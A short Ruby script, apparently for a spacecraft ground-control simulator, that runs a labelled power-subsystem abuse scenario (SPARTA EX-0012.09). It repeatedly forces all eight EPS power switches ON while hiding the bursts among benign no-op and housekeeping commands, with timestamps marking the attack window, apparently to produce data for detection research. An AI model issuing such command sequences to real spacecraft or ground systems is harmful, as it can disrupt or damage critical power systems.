# eps_abuse.rb (SPARTA EX-0012.09)
def ts(l); puts "#{l} #{Time.now.utc.strftime('%H:%M:%S')}"; end
BENIGN = ["GENERIC_ADCS GENERIC_ADCS_NOOP_CC",
          "GENERIC_EPS GENERIC_EPS_NOOP_CC",
          "GENERIC_REACTION_WHEEL GENERIC_RW_NOOP_CC",
          "GENERIC_ADCS GENERIC_ADCS_REQ_HK",
          "GENERIC_EPS GENERIC_EPS_REQ_HK"]
RUN_SECONDS = 350
ts("RUN_START"); ts("ATTACK_START")
(0..7).each { |s| cmd("GENERIC_EPS GENERIC_EPS_SWITCH_CC with SWITCH_NUMBER #{s}, STATE ON") }
t=Time.now+RUN_SECONDS; i=0
while Time.now < t
  cmd(BENIGN[i % BENIGN.length]); i+=1; wait(1)
  (0..7).each { |s| cmd("GENERIC_EPS GENERIC_EPS_SWITCH_CC with SWITCH_NUMBER #{s}, STATE ON") } if i % 60 == 0
end
ts("ATTACK_END"); ts("RUN_DONE")
